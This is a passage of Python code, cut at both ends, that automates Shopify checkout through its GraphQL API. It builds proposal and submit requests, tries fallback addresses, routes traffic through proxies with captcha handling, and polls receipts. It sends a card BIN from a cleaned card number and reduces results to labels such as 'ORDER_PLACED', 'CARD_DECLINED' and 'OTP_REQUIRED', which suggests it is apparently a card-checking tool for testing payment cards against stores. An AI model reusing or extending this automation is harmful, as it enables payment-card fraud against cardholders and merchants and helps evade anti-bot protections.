                    'analytics': {'requestUrl': checkout_url}
                }

                if signed_handles:
                    submit_variables['input']['deliveryExpectations'] = {
                        'deliveryExpectationLines': [{'signedHandle': sh} for sh in signed_handles]
                    }
                if checkpoint_data:
                    submit_variables['input']['checkpointData'] = checkpoint_data

                if _payment_terms_id:
                    submit_variables['input']['paymentFlexibilityPaymentTermsTemplate'] = {
                        'id': _payment_terms_id
                    }

                _delivery_retried = [False]

                async def _addr_fallback_submit(fb_addr):
                    try:
                        _fcc = fb_addr["countryCode"]
                        _fph = fb_addr["phone"]
                        _fst = fb_addr["address1"]
                        _fci = fb_addr["city"]
                        _fzn = fb_addr["zoneCode"]
                        _fzip = fb_addr["postalCode"]

                        _fd = {
                            'query': QUERY_PROPOSAL_SHIPPING,
                            'variables': {
                                'sessionInput': {'sessionToken': sst},
                                'queueToken': queueToken or '',
                                'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                                'delivery': {
                                    'deliveryLines': [{
                                        'destination': {'partialStreetAddress': {
                                            'address1': _fst, 'address2': address2, 'city': _fci,
                                            'countryCode': _fcc, 'postalCode': _fzip,
                                            'firstName': firstName, 'lastName': lastName,
                                            'zoneCode': _fzn, 'phone': _fph
                                        }},
                                        'selectedDeliveryStrategy': {
                                            'deliveryStrategyMatchingConditions': {
                                                'estimatedTimeInTransit': {'any': True},
                                                'shipments': {'any': True}
                                            },
                                            'options': {}
                                        },
                                        'targetMerchandiseLines': {'any': True},
                                        'deliveryMethodTypes': ['SHIPPING'],
                                        'expectedTotalPrice': {'any': True},
                                        'destinationChanged': True
                                    }],
                                    'noDeliveryRequired': [],
                                    'useProgressiveRates': False,
                                    'prefetchShippingRatesStrategy': None,
                                    'supportsSplitShipping': True
                                },
                                'deliveryExpectations': {'deliveryExpectationLines': []},
                                'merchandise': {
                                    'merchandiseLines': [{
                                        'stableId': stableId or '1',
                                        'merchandise': {
                                            'productVariantReference': {
                                                'id': f'gid://shopify/ProductVariantMerchandise/{merch}',
                                                'variantId': f'gid://shopify/ProductVariant/{variant_id}',
                                                'properties': [], 'sellingPlanId': None, 'sellingPlanDigest': None
                                            }
                                        },
                                        'quantity': {'items': {'value': 1}},
                                        'expectedTotalPrice': {'any': True},
                                        'lineComponentsSource': None, 'lineComponents': []
                                    }]
                                },
                                'payment': {
                                    'totalAmount': {'any': True}, 'paymentLines': [],
                                    'billingAddress': {'streetAddress': {
                                        'address1': '', 'city': '', 'countryCode': _fcc,
                                        'lastName': '', 'zoneCode': _fzn, 'phone': ''
                                    }}
                                },
                                'buyerIdentity': {
                                    'customer': {'presentmentCurrency': currency, 'countryCode': _fcc},
                                    'email': email, 'emailChanged': False, 'phoneCountryCode': _fcc,
                                    'marketingConsent': [{'email': {'value': email}}],
                                    'shopPayOptInPhone': {'countryCode': _fcc}, 'rememberMe': False
                                },
                                'tip': {'tipLines': []},
                                'taxes': {
                                    'proposedAllocations': None,
                                    'proposedTotalAmount': {'value': {'amount': '0', 'currencyCode': currency}},
                                    'proposedTotalIncludedAmount': None,
                                    'proposedMixedStateTotalAmount': None,
                                    'proposedExemptions': []
                                },
                                'note': {'message': None, 'customAttributes': []},
                                'localizationExtension': {'fields': []}, 'nonNegotiableTerms': None,
                                'scriptFingerprint': {
                                    'signature': None, 'signatureUuid': None, 'lineItemScriptChanges': [],
                                    'paymentScriptChanges': [], 'shippingScriptChanges': []
                                },
                                'optionalDuties': {'buyerRefusesDuties': False},
                                'transformerFingerprintV2': transformer_fingerprint_v2
                            },
                            'operationName': 'Proposal'
                        }
                        if checkpoint_data:
                            _fd['variables']['checkpointData'] = checkpoint_data

                        _, _tp1, _ = await make_graphql_request_with_captcha_handling(
                            session, graphql_url, _gql_params, headers, _fd,
                            checkout_url, max_retries=1, proxy=proxy
                        )
                        _new_strat = delivery_strategy
                        _new_ship = shipping_amount
                        _new_tax = tax_amount
                        _new_queue_token = queueToken
                        _new_handles = list(signed_handles) if signed_handles else []
                        try:
                            _jp1 = json.loads(_tp1)
                            _res1 = (((_jp1.get('data') or {}).get('session') or {}).get('negotiate') or {}).get('result') or {}
                            _new_queue_token = _res1.get('queueToken') or queueToken
                            _sell1 = _res1.get('sellerProposal', {})
                            _del1 = _sell1.get('delivery', {})
                            if _del1.get('__typename') == 'FilledDeliveryTerms':
                                _avail1 = (_del1.get('deliveryLines') or [{}])[0].get('availableDeliveryStrategies', [])
                                if _avail1:
                                    _new_strat = _avail1[0].get('handle', delivery_strategy)
                                    try:
                                        _new_ship = float(_avail1[0].get('amount', {}).get('value', {}).get('amount', '0'))
                                    except Exception:
                                        pass
                            _tax1 = _sell1.get('tax', {})
                            if _tax1.get('__typename') == 'FilledTaxTerms':
                                try:
                                    _new_tax = float(_tax1.get('totalTaxAmount', {}).get('value', {}).get('amount', '0'))
                                except Exception:
                                    pass
                            _dexp1 = _sell1.get('deliveryExpectations') or {}
                            _extracted_fb = []
                            _seen_fb = set()
                            for _el in (_dexp1.get('deliveryExpectations') or []):
                                if isinstance(_el, dict) and _el.get('signedHandle'):
                                    if _el['signedHandle'] not in _seen_fb:
                                        _extracted_fb.append(_el['signedHandle'])
                                        _seen_fb.add(_el['signedHandle'])
                            if _extracted_fb:
                                _new_handles = _extracted_fb
                        except Exception:
                            pass

                        _fd['query'] = QUERY_PROPOSAL_DELIVERY
                        _fd['variables']['queueToken'] = _new_queue_token or ''
                        _fd['variables']['delivery']['deliveryLines'][0]['selectedDeliveryStrategy'] = {
                            'deliveryStrategyByHandle': {'handle': _new_strat or '', 'customDeliveryRate': False},
                            'options': {}
                        }
                        _fd['variables']['delivery']['deliveryLines'][0]['targetMerchandiseLines'] = {
                            'lines': [{'stableId': stableId or '1'}]
                        }
                        _fd['variables']['delivery']['deliveryLines'][0]['expectedTotalPrice'] = {
                            'value': {'amount': str(_new_ship), 'currencyCode': currency}
                        }
                        _fd['variables']['delivery']['deliveryLines'][0]['destinationChanged'] = False
                        _fd['variables']['payment']['billingAddress'] = {'streetAddress': {
                            'address1': _fst, 'address2': address2, 'city': _fci,
                            'countryCode': _fcc, 'postalCode': _fzip,
                            'firstName': firstName, 'lastName': lastName,
                            'zoneCode': _fzn, 'phone': _fph
                        }}
                        await make_graphql_request_with_captcha_handling(
                            session, graphql_url, _gql_params, headers, _fd,
                            checkout_url, max_retries=1, proxy=proxy
                        )

                        _fb_bill = {
                            'address1': _fst, 'address2': address2, 'city': _fci,
                            'countryCode': _fcc, 'postalCode': _fzip,
                            'firstName': firstName, 'lastName': lastName,
                            'zoneCode': _fzn, 'phone': _fph
                        }
                        _inp = submit_variables['input']

                        _fb_payment = {
                            'totalAmount': {'any': True},
                            'paymentLines': [{
                                'paymentMethod': {
                                    'directPaymentMethod': {
                                        'paymentMethodIdentifier': payment_identifier,
                                        'sessionId': token,
                                        'billingAddress': {'streetAddress': _fb_bill},
                                        'cardSource': None
                                    },
                                    'giftCardPaymentMethod': None,
                                    'ownedGiftCardPaymentMethod': None,
                                    'redeemablePaymentMethod': None,
                                    'walletPaymentMethod': None,
                                    'walletsPlatformPaymentMethod': None,
                                    'localPaymentMethod': None,
                                    'paymentOnDeliveryMethod': None,
                                    'paymentOnDeliveryMethod2': None,
                                    'manualPaymentMethod': None,
                                    'customPaymentMethod': None,
                                    'offsitePaymentMethod': None,
                                    'customOnsitePaymentMethod': None,
                                    'deferredPaymentMethod': None,
                                    'customerCreditCardPaymentMethod': None,
                                    'paypalBillingAgreementPaymentMethod': None,
                                    'remotePaymentInstrument': None
                                },
                                'amount': {'any': True},
                                'dueAt': None
                            }],
                            'billingAddress': {'streetAddress': _fb_bill},
                            'creditCardBin': cc_clean[:8],
                            'allowStoreCredit': False
                        }

                        _fb_sv = {
                            'input': {
                                **_inp,
                                'queueToken': _new_queue_token or '',
                                'delivery': {
                                    **_inp.get('delivery', {}),
                                    'deliveryLines': [{
                                        **(_inp.get('delivery', {}).get('deliveryLines') or [{}])[0],
                                        'destination': {'streetAddress': _fb_bill},
                                        'selectedDeliveryStrategy': {
                                            'deliveryStrategyByHandle': {
                                                'handle': _new_strat or '', 'customDeliveryRate': False
                                            },
                                            'options': {'phone': _fph}
                                        },
                                        'expectedTotalPrice': {
                                            'value': {'amount': str(_new_ship), 'currencyCode': currency}
                                        }
                                    }]
                                },
                                'payment': _fb_payment,
                                'buyerIdentity': {
                                    **_inp.get('buyerIdentity', {}),
                                    'customer': {'presentmentCurrency': currency, 'countryCode': _fcc},
                                    'phoneCountryCode': _fcc,
                                    'shopPayOptInPhone': {'number': _fph, 'countryCode': _fcc}
                                },
                                'taxes': {
                                    'proposedAllocations': None,
                                    'proposedTotalAmount': {'value': {'amount': str(_new_tax), 'currencyCode': currency}},
                                    'proposedTotalIncludedAmount': None,
                                    'proposedMixedStateTotalAmount': None,
                                    'proposedExemptions': []
                                }
                            },
                            'attemptToken': f"{attempt_token}-fb{random.randint(1000,9999)}",
                            'metafields': [],
                            'analytics': {'requestUrl': checkout_url}
                        }
                        if _new_handles:
                            _fb_sv['input']['deliveryExpectations'] = {
                                'deliveryExpectationLines': [{'signedHandle': sh} for sh in _new_handles]
                            }
                        if checkpoint_data:
                            _fb_sv['input']['checkpointData'] = checkpoint_data
                        else:
                            _fb_sv['input'].pop('checkpointData', None)

                        _fb_submit = {
                            'query': MUTATION_SUBMIT,
                            'variables': _fb_sv,
                            'operationName': 'SubmitForCompletion'
                        }
                        _, _fb_txt, _ = await make_graphql_request_with_captcha_handling(
                            session, graphql_url, _submit_params, headers, _fb_submit,
                            checkout_url, max_retries=1, proxy=proxy
                        )
                        _ft = ''
                        try:
                            _fj = json.loads(_fb_txt)
                            _fsr = _fj.get('data', {}).get('submitForCompletion', {})
                            _ft = _fsr.get('__typename', '')
                            if _ft in ('SubmitSuccess', 'SubmittedForCompletion', 'SubmitAlreadyAccepted', 'SubmitSuccessWithReceipt'):
                                return True, 'ORDER_PLACED', gateway, total_price, currency
                            elif _ft == 'SubmitFailed':
                                for _e in _fsr.get('errors', []):
                                    _ec = _e.get('code', '')
                                    _ed = _e.get('localizedMessage') or _e.get('message', '')
                                    if _ec:
                                        return False, _ed or _ec, gateway, total_price, currency
                                return False, 'Submit Failed', gateway, total_price, currency
                            elif _ft == 'SubmitRejected':
                                for _e in _fsr.get('errors', []):
                                    _ec = _e.get('code', '')
                                    _ed = _e.get('localizedMessage') or _e.get('message', '')
                                    _CM = {
                                        'DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE':
                                            'No delivery available (site ships locally only)',
                                        'DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE':
                                            'No delivery available (site ships locally only)',
                                        'REQUIRED_ARTIFACTS_UNAVAILABLE': 'Checkout requirements not met',
                                    }
                                    if _ec in _CM:
                                        return False, _CM[_ec], gateway, total_price, currency
                                    if _ec:
                                        return False, _ec, gateway, total_price, currency
                                return False, 'Submit Rejected', gateway, total_price, currency
                        except Exception:
                            pass
                        if _ft:
                            return False, f"Unhandled submit type: {_ft}", gateway, total_price, currency
                        return False, "Unparseable fallback submit", gateway, total_price, currency
                    except Exception as e:
                        return False, str(e), gateway, total_price, currency

                async def _reprop_and_submit():
                    nonlocal total_price, running_total, queueToken, checkpoint_data
                    try:
                        if not _requires_shipping:
                            _dfd = {
                                'query': QUERY_PROPOSAL_SHIPPING,
                                'variables': {
                                    'sessionInput': {'sessionToken': sst},
                                    'queueToken': queueToken or '',
                                    'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                                    'delivery': {
                                        'deliveryLines': [{
                                            'selectedDeliveryStrategy': {
                                                'deliveryStrategyMatchingConditions': {
                                                    'estimatedTimeInTransit': {'any': True},
                                                    'shipments': {'any': True}
                                                },
                                                'options': {}
                                            },
                                            'targetMerchandiseLines': {'any': True},
                                            'deliveryMethodTypes': ['NONE'],
                                            'expectedTotalPrice': {'any': True},
                                            'destinationChanged': True
                                        }],
                                        'noDeliveryRequired': [],
                                        'useProgressiveRates': False,
                                        'prefetchShippingRatesStrategy': None,
                                        'supportsSplitShipping': True
                                    },
                                    'deliveryExpectations': {'deliveryExpectationLines': []},
                                    'merchandise': ship_json_data['variables']['merchandise'],
                                    'payment': {
                                        'totalAmount': {'any': True}, 'paymentLines': [],
                                        'billingAddress': {'streetAddress': {
                                            'address1': '', 'city': '', 'countryCode': country_code,
                                            'lastName': '', 'zoneCode': state, 'phone': ''
                                        }}
                                    },
                                    'buyerIdentity': ship_json_data['variables']['buyerIdentity'],
                                    'tip': {'tipLines': []},
                                    'taxes': {
                                        'proposedAllocations': None,
                                        'proposedTotalAmount': {'value': {'amount': '0', 'currencyCode': currency}},
                                        'proposedTotalIncludedAmount': None,
                                        'proposedMixedStateTotalAmount': None,
                                        'proposedExemptions': []
                                    },
                                    'note': {'message': None, 'customAttributes': []},
                                    'localizationExtension': {'fields': []},
                                    'nonNegotiableTerms': None,
                                    'scriptFingerprint': {
                                        'signature': None, 'signatureUuid': None,
                                        'lineItemScriptChanges': [], 'paymentScriptChanges': [],
                                        'shippingScriptChanges': []
                                    },
                                    'optionalDuties': {'buyerRefusesDuties': False},
                                    'transformerFingerprintV2': transformer_fingerprint_v2
                                },
                                'operationName': 'Proposal'
                            }
                            _, _dt, _ = await make_graphql_request_with_captcha_handling(
                                session, graphql_url, _gql_params, headers, _dfd,
                                checkout_url, max_retries=1, proxy=proxy
                            )
                            _new_qt = queueToken
                            try:
                                _dj = json.loads(_dt)
                                _dr = (((_dj.get('data') or {}).get('session') or {}).get('negotiate') or {}).get('result') or {}
                                _new_qt = _dr.get('queueToken') or queueToken
                                queueToken = _new_qt
                            except Exception:
                                pass
                            _dsv = {
                                'input': {
                                    **submit_variables['input'],
                                    'queueToken': _new_qt or '',
                                    'delivery': {
                                        'deliveryLines': [{
                                            'selectedDeliveryStrategy': {
                                                'deliveryStrategyMatchingConditions': {
                                                    'estimatedTimeInTransit': {'any': True},
                                                    'shipments': {'any': True}
                                                },
                                                'options': {}
                                            },
                                            'targetMerchandiseLines': {'lines': [{'stableId': stableId or '1'}]},
                                            'deliveryMethodTypes': ['NONE'],
                                            'expectedTotalPrice': {'any': True},
                                            'destinationChanged': True
                                        }],
                                        'noDeliveryRequired': [],
                                        'useProgressiveRates': False,
                                        'prefetchShippingRatesStrategy': None,
                                        'supportsSplitShipping': True
                                    },
                                },
                                'attemptToken': f"{attempt_token}-d{random.randint(1000,9999)}",
                                'metafields': [],
                                'analytics': {'requestUrl': checkout_url}
                            }
                            _dsd = {'query': MUTATION_SUBMIT, 'variables': _dsv, 'operationName': 'SubmitForCompletion'}
                            _, _dst, _ = await make_graphql_request_with_captcha_handling(
                                session, graphql_url, _submit_params, headers, _dsd,
                                checkout_url, max_retries=1, proxy=proxy
                            )
                            try:
                                _djr = json.loads(_dst)
                                _dsr = _djr.get('data', {}).get('submitForCompletion', {})
                                _drt = _dsr.get('__typename', '')
                                if _drt in ('SubmitSuccess', 'SubmittedForCompletion', 'SubmitAlreadyAccepted', 'SubmitSuccessWithReceipt'):
                                    return True, 'ORDER_PLACED', gateway, total_price, currency
                                elif _drt == 'SubmitFailed':
                                    _dfr = _dsr.get('reason', 'DECLINED')
                                    return False, extract_clean_response(str(_dfr)), gateway, total_price, currency
                                elif _drt == 'SubmitRejected':
                                    _de = (_dsr.get('errors') or [{}])[0]
                                    _dc = _de.get('code', '')
                                    _dm = _de.get('localizedMessage') or _de.get('nonLocalizedMessage') or _dc or 'DECLINED'
                                    return False, extract_clean_response(_dm), gateway, total_price, currency
                            except Exception:
                                pass
                            return False, 'CARD_DECLINED', gateway, total_price, currency

                        _fd1 = {
                            'query': QUERY_PROPOSAL_SHIPPING,
                            'variables': {
                                'sessionInput': {'sessionToken': sst},
                                'queueToken': queueToken or '',
                                'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                                'delivery': {
                                    'deliveryLines': [{
                                        'destination': {'partialStreetAddress': {
                                            'address1': street, 'address2': address2, 'city': city,
                                            'countryCode': country_code, 'postalCode': s_zip,
                                            'firstName': firstName, 'lastName': lastName,
                                            'zoneCode': state, 'phone': phone
                                        }},
                                        'selectedDeliveryStrategy': {
                                            'deliveryStrategyMatchingConditions': {
                                                'estimatedTimeInTransit': {'any': True},
                                                'shipments': {'any': True}
                                            },
                                            'options': {}
                                        },
                                        'targetMerchandiseLines': {'any': True},
                                        'deliveryMethodTypes': ['SHIPPING'],
                                        'expectedTotalPrice': {'any': True},
                                        'destinationChanged': False
                                    }],
                                    'noDeliveryRequired': [],
                                    'useProgressiveRates': False,
                                    'prefetchShippingRatesStrategy': None,
                                    'supportsSplitShipping': True
                                },
                                'deliveryExpectations': {'deliveryExpectationLines': []},
                                'merchandise': ship_json_data['variables']['merchandise'],
                                'payment': {
                                    'totalAmount': {'any': True}, 'paymentLines': [],
                                    'billingAddress': {'streetAddress': {
                                        'address1': '', 'city': '', 'countryCode': country_code,
                                        'lastName': '', 'zoneCode': state, 'phone': ''
                                    }}
                                },
                                'buyerIdentity': ship_json_data['variables']['buyerIdentity'],
                                'tip': {'tipLines': []},
                                'taxes': {
                                    'proposedAllocations': None,
                                    'proposedTotalAmount': {'value': {'amount': '0', 'currencyCode': currency}},
                                    'proposedTotalIncludedAmount': None,
                                    'proposedMixedStateTotalAmount': None,
                                    'proposedExemptions': []
                                },
                                'note': {'message': None, 'customAttributes': []},
                                'localizationExtension': {'fields': []},
                                'nonNegotiableTerms': None,
                                'scriptFingerprint': {
                                    'signature': None, 'signatureUuid': None,
                                    'lineItemScriptChanges': [], 'paymentScriptChanges': [],
                                    'shippingScriptChanges': []
                                },
                                'optionalDuties': {'buyerRefusesDuties': False}
                            },
                            'operationName': 'Proposal'
                        }
                        _, _tp1, _ = await make_graphql_request_with_captcha_handling(
                            session, graphql_url, _gql_params, headers, _fd1,
                            checkout_url, max_retries=1, proxy=proxy
                        )
                        _new_strat = delivery_strategy
                        _new_ship = shipping_amount
                        _new_tax = tax_amount
                        _new_run = running_total
                        try:
                            _jp1 = json.loads(_tp1)
                            _sell1 = _jp1.get('data', {}).get('session', {}).get('negotiate', {}).get('result', {}).get('sellerProposal', {})
                            _del1 = _sell1.get('delivery', {})
                            if _del1.get('__typename') == 'FilledDeliveryTerms':
                                _avail1 = (_del1.get('deliveryLines') or [{}])[0].get('availableDeliveryStrategies', [])
                                if _avail1:
                                    _new_strat = _avail1[0].get('handle', delivery_strategy)
                                    try:
                                        _new_ship = float(_avail1[0].get('amount', {}).get('value', {}).get('amount', '0'))
                                    except Exception:
                                        pass
                            _tax1 = _sell1.get('tax', {})
                            if _tax1.get('__typename') == 'FilledTaxTerms':
                                try:
                                    _new_tax = float(_tax1.get('totalTaxAmount', {}).get('value', {}).get('amount', '0'))
                                except Exception:
                                    pass
                            _rt1 = _sell1.get('runningTotal', {})
                            if isinstance(_rt1, dict):
                                _rta1 = _rt1.get('value', {}).get('amount')
                                if _rta1:
                                    _new_run = _rta1
                        except Exception:
                            pass

                        _reprop_json_data = {
                            'query': QUERY_PROPOSAL_DELIVERY,
                            'variables': {
                                'sessionInput': {'sessionToken': sst},
                                'queueToken': queueToken or '',
                                'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                                'delivery': {
                                    'deliveryLines': [{
                                        'destination': {'streetAddress': {
                                            'address1': street, 'address2': address2, 'city': city,
                                            'countryCode': country_code, 'postalCode': s_zip,
                                            'firstName': firstName, 'lastName': lastName,
                                            'zoneCode': state, 'phone': phone
                                        }},
                                        'selectedDeliveryStrategy': {
                                            'deliveryStrategyByHandle': {
                                                'handle': _new_strat or '', 'customDeliveryRate': False
                                            },
                                            'options': {}
                                        },
                                        'targetMerchandiseLines': {'lines': [{'stableId': stableId or '1'}]},
                                        'deliveryMethodTypes': ['SHIPPING'],
                                        'expectedTotalPrice': {'value': {'amount': str(_new_ship), 'currencyCode': currency}},
                                        'destinationChanged': False
                                    }],
                                    'noDeliveryRequired': [],
                                    'useProgressiveRates': False,
                                    'prefetchShippingRatesStrategy': None,
                                    'supportsSplitShipping': True
                                },
                                'deliveryExpectations': {'deliveryExpectationLines': []},
                                'merchandise': ship_json_data['variables']['merchandise'],
                                'payment': {
                                    'totalAmount': {'any': True}, 'paymentLines': [],
                                    'billingAddress': {'streetAddress': {
                                        'address1': street, 'address2': address2, 'city': city,
                                        'countryCode': country_code, 'postalCode': s_zip,
                                        'firstName': firstName, 'lastName': lastName,
                                        'zoneCode': state, 'phone': phone
                                    }}
                                },
                                'buyerIdentity': {
                                    'customer': {'presentmentCurrency': currency, 'countryCode': country_code},
                                    'email': email, 'emailChanged': False,
                                    'phoneCountryCode': country_code,
                                    'marketingConsent': [{'email': {'value': email}}],
                                    'shopPayOptInPhone': {'number': phone, 'countryCode': country_code},
                                    'rememberMe': False
                                },
                                'tip': {'tipLines': []},
                                'taxes': {
                                    'proposedAllocations': None,
                                    'proposedTotalAmount': {'value': {'amount': str(_new_tax), 'currencyCode': currency}},
                                    'proposedTotalIncludedAmount': None,
                                    'proposedMixedStateTotalAmount': None,
                                    'proposedExemptions': []
                                },
                                'note': {'message': None, 'customAttributes': []},
                                'localizationExtension': {'fields': []},
                                'nonNegotiableTerms': None,
                                'scriptFingerprint': {
                                    'signature': None, 'signatureUuid': None,
                                    'lineItemScriptChanges': [], 'paymentScriptChanges': [],
                                    'shippingScriptChanges': []
                                },
                                'optionalDuties': {'buyerRefusesDuties': False},
                                'transformerFingerprintV2': transformer_fingerprint_v2
                            },
                            'operationName': 'Proposal'
                        }
                        if checkpoint_data:
                            _reprop_json_data['variables']['checkpointData'] = checkpoint_data

                        _, _t2, _ = await make_graphql_request_with_captcha_handling(
                            session, graphql_url, _gql_params, headers, _reprop_json_data,
                            checkout_url, max_retries=1, proxy=proxy
                        )

                        _new_queue_token = queueToken
                        _new_checkpoint = checkpoint_data
                        _new_handles = list(signed_handles) if signed_handles else []
                        try:
                            _j2 = json.loads(_t2)
                            _res2 = ((((_j2.get('data') or {}).get('session') or {}).get('negotiate') or {}).get('result') or {})
                            _new_queue_token = _res2.get('queueToken') or queueToken
                            _new_checkpoint = _res2.get('checkpointData') or checkpoint_data
                            queueToken = _new_queue_token
                            checkpoint_data = _new_checkpoint
                            _sp2 = _res2.get('sellerProposal') or {}
                            _dexp2 = _sp2.get('deliveryExpectations') or {}
                            _extracted = []
                            _seen2 = set()
                            for _el in (_dexp2.get('deliveryExpectations') or []):
                                if isinstance(_el, dict) and _el.get('signedHandle'):
                                    if _el['signedHandle'] not in _seen2:
                                        _extracted.append(_el['signedHandle'])
                                        _seen2.add(_el['signedHandle'])
                            if _extracted:
                                _new_handles = _extracted
                            _deld = _sp2.get('delivery') or {}
                            if _deld.get('__typename') == 'FilledDeliveryTerms':
                                _dl = _deld.get('deliveryLines') or []
                                if _dl:
                                    _sel = _dl[0].get('selectedDeliveryStrategy') or {}
                                    _avail = _dl[0].get('availableDeliveryStrategies') or []
                                    if _sel.get('handle'):
                                        _new_strat = _sel['handle']
                                    elif _avail:
                                        _new_strat = _avail[0].get('handle', _new_strat)
                                    if _avail:
                                        _amt = _avail[0].get('amount') or {}
                                        try:
                                            _new_ship = float(_amt.get('value', {}).get('amount') or _amt.get('amount') or '0')
                                        except (ValueError, TypeError):
                                            pass
                            _dtax = _sp2.get('tax') or {}
                            if _dtax.get('__typename') == 'FilledTaxTerms':
                                _dta = _dtax.get('totalTaxAmount') or {}
                                try:
                                    _new_tax = float(_dta.get('value', {}).get('amount') or _dta.get('amount') or '0')
                                except (ValueError, TypeError):
                                    pass
                            _dtot = _sp2.get('total') or _sp2.get('runningTotal') or {}
                            _dtot_amt = _dtot.get('value', {}).get('amount') or _dtot.get('amount')
                            if _dtot_amt:
                                _new_run = _dtot_amt
                        except Exception:
                            pass

                        _new_tp = str(round(float(_new_run) + _new_ship + _new_tax, 2)) if _new_run else total_price
                        total_price = _new_tp
                        running_total = _new_run

                        _fb_bill = {'streetAddress': {
                            'address1': street, 'address2': address2, 'city': city,
                            'countryCode': country_code, 'postalCode': s_zip,
                            'firstName': firstName, 'lastName': lastName,
                            'zoneCode': state, 'phone': phone
                        }}
                        _nsv = {
                            'input': {
                                'sessionInput': {'sessionToken': sst},
                                'queueToken': _new_queue_token or '',
                                'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                                'delivery': {
                                    'deliveryLines': [{
                                        'destination': _fb_bill,
                                        'selectedDeliveryStrategy': {
                                            'deliveryStrategyByHandle': {
                                                'handle': _new_strat or '', 'customDeliveryRate': False
                                            },
                                            'options': {'phone': phone}
                                        },
                                        'targetMerchandiseLines': {'lines': [{'stableId': stableId or '1'}]},
                                        'deliveryMethodTypes': ['SHIPPING', 'LOCAL'],
                                        'expectedTotalPrice': {
                                            'value': {'amount': str(_new_ship), 'currencyCode': currency}
                                        },
                                        'destinationChanged': False
                                    }],
                                    'noDeliveryRequired': [],
                                    'useProgressiveRates': True,
                                    'prefetchShippingRatesStrategy': None,
                                    'supportsSplitShipping': True
                                },
                                'merchandise': submit_variables['input']['merchandise'],
                                'payment': {
                                    'totalAmount': {'any': True},
                                    'paymentLines': [{
                                        'paymentMethod': {
                                            'directPaymentMethod': {
                                                'paymentMethodIdentifier': payment_identifier,
                                                'sessionId': token,
                                                'billingAddress': _fb_bill,
                                                'cardSource': None
                                            }
                                        },
                                        'amount': {'any': True},
                                        'dueAt': None
                                    }],
                                    'billingAddress': _fb_bill,
                                    'creditCardBin': cc_clean[:8],
                                    'allowStoreCredit': False
                                },
                                'buyerIdentity': submit_variables['input']['buyerIdentity'],
                                'taxes': {
                                    'proposedAllocations': None,
                                    'proposedTotalAmount': {'value': {'amount': str(_new_tax), 'currencyCode': currency}},
                                    'proposedTotalIncludedAmount': None,
                                    'proposedMixedStateTotalAmount': None,
                                    'proposedExemptions': []
                                },
                                'tip': {'tipLines': []},
                                'note': {'message': None, 'customAttributes': []},
                                'localizationExtension': {'fields': []},
                                'nonNegotiableTerms': None,
                                'optionalDuties': {'buyerRefusesDuties': False}
                            },
                            'attemptToken': f"{attempt_token}-r{random.randint(1000,9999)}",
                            'metafields': [],
                            'analytics': {'requestUrl': checkout_url}
                        }
                        if _new_handles:
                            _nsv['input']['deliveryExpectations'] = {
                                'deliveryExpectationLines': [{'signedHandle': sh} for sh in _new_handles]
                            }
                        if _new_checkpoint:
                            _nsv['input']['checkpointData'] = _new_checkpoint

                        _nsd = {'query': MUTATION_SUBMIT, 'variables': _nsv, 'operationName': 'SubmitForCompletion'}
                        _, _ts, _ = await make_graphql_request_with_captcha_handling(
                            session, graphql_url, _submit_params, headers, _nsd,
                            checkout_url, max_retries=1, proxy=proxy
                        )
                        if not _ts or not _ts.strip() or _ts.strip().lower().startswith('<'):
                            return False, "CARD_DECLINED", gateway, total_price, currency
                        try:
                            _js = json.loads(_ts)
                            _sds = _js.get('data', {}).get('submitForCompletion', {})
                            _rts = _sds.get('__typename', '')
                            if _rts in ('SubmitSuccess', 'SubmittedForCompletion', 'SubmitAlreadyAccepted', 'SubmitSuccessWithReceipt'):
                                _rcs = _sds.get('receipt') or {}
                                if _rcs.get('__typename') == 'ProcessedReceipt':
                                    return True, "ORDER_PLACED", gateway, total_price, currency
                                _rid2 = _rcs.get('id')
                                if _rid2:
                                    await asyncio.sleep(2)
                                    _pd = {'query': QUERY_POLL, 'variables': {'receiptId': _rid2, 'sessionToken': sst}, 'operationName': 'PollForReceipt'}
                                    for _ in range(3):
                                        _, _pt, _ = await make_graphql_request_with_captcha_handling(
                                            session, graphql_url, _poll_params, headers, _pd,
                                            checkout_url, max_retries=1, proxy=proxy
                                        )
                                        if is_captcha_required(_pt):
                                            return True, "CARD_DECLINED", gateway, total_price, currency
                                        try:
                                            _pj = json.loads(_pt)
                                            _prd = _pj.get('data', {}).get('receipt', {})
                                            if _prd:
                                                _ptn = _prd.get('__typename', '')
                                                if _ptn == 'ProcessedReceipt':
                                                    return True, "ORDER_PLACED", gateway, total_price, currency
                                                elif _ptn == 'FailedReceipt':
                                                    _pe = _prd.get('processingError', {})
                                                    _pet = _pe.get('__typename', '')
                                                    if _pet == 'PaymentFailed':
                                                        _pc = _pe.get('code', '')
                                                        _pm = _pe.get('messageUntranslated', '')
                                                        if _pc in ('GENERIC_ERROR', 'PAYMENT_FAILED', '') and _pm:
                                                            return True, _pm, gateway, total_price, currency
                                                        return True, _pc if _pc else 'PAYMENT_FAILED', gateway, total_price, currency
                                                    return True, _pe.get('code') or _pet or 'UNKNOWN_ERROR', gateway, total_price, currency
                                                elif _ptn == 'ActionRequiredReceipt':
                                                    return True, "OTP_REQUIRED", gateway, total_price, currency
                                                if _ptn in ('ProcessingReceipt', 'WaitingReceipt'):
                                                    await asyncio.sleep(2)
                                                    continue
                                        except Exception:
                                            pass
                                        if 'WaitingReceipt' in _pt:
                                            await asyncio.sleep(2)
                                        else:
                                            break
                                    return False, "Poll timeout", gateway, total_price, currency
                            elif _rts == 'SubmitRejected':
                                _es = (_sds.get('errors') or [{}])[0]
                                _cs = _es.get('localizedMessage') or _es.get('nonLocalizedMessage') or _es.get('code', 'DECLINED')
                                _cs_chk = (_cs + ' ' + _es.get('code', '').replace('_', ' ')).lower()
                                if 'missing credit card session' in _cs_chk or 'credit card session information' in _cs_chk:
                                    _cs = 'CARD_DECLINED'
                                return False, _cs, gateway, total_price, currency
                            elif _rts == 'SubmitFailed':
                                return False, _sds.get('reason', 'Payment failed'), gateway, total_price, currency
                            return False, "CARD_DECLINED", gateway, total_price, currency
                        except Exception as _e:
                            return False, str(_e), gateway, total_price, currency
                    except Exception as _ex:
                        logger.debug(f"_reprop_and_submit exception: {_ex}")
                        return None

                submit_json_data = {
                    'query': MUTATION_SUBMIT,
                    'variables': submit_variables,
